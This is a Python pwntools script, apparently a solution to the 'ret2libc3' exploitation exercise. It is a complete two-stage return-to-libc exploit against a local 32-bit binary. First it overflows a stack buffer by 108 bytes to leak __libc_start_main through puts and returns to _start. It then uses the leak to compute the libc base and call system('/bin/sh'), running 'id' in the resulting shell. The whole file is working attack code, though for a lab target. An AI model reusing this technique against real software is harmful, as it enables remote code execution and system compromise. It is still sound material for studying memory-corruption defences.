#!/usr/bin/env python3
"""ret2libc3：程序里既没有 system 也没有 "/bin/sh"，两段式利用。

第一段：puts(got["__libc_start_main"]) 泄漏 libc 里的真实地址，返回 _start 重跑；
第二段：用泄漏值算出 libc 基址，再拼 system("/bin/sh")。
"""
import os

from pwn import *

context.log_level = "info"
context.arch = "i386"
context.os = "linux"

BIN = "./bin/ret2libc3"
OFFSET = 108
LIBC_CANDIDATES = [
    "/lib/i386-linux-gnu/libc.so.6",
    "/lib32/libc.so.6",
]

elf = ELF(BIN)
libc_path = next(p for p in LIBC_CANDIDATES if os.path.exists(p))
libc = ELF(libc_path, checksec=False)

puts_plt = elf.plt["puts"]
start = elf.symbols["_start"]
got_lsm = elf.got["__libc_start_main"]

log.success("puts@plt = %#x, _start = %#x" % (puts_plt, start))
log.success("__libc_start_main@got = %#x" % got_lsm)
log.success("libc = %s" % libc_path)

p = process(BIN)
p.recv(timeout=0.3)

# 第一段：泄漏
p.sendline(flat(b"A" * OFFSET, puts_plt, start, got_lsm))
leak = u32(p.recvn(4))
libc_base = leak - libc.symbols["__libc_start_main"]
system = libc_base + libc.symbols["system"]
binsh = libc_base + next(libc.search(b"/bin/sh"))

log.success("leaked __libc_start_main = %#x" % leak)
log.success("libc base = %#x" % libc_base)
log.success("system = %#x, \"/bin/sh\" = %#x" % (system, binsh))

# 第二段：_start 重跑后再次溢出
p.recv(timeout=0.3)
p.sendline(flat(b"A" * OFFSET, system, 0xDEADBEEF, binsh))

p.sendline(b"id; echo RET2LIBC3_OK")
print(p.recvall(timeout=2).decode("utf-8", "replace"))
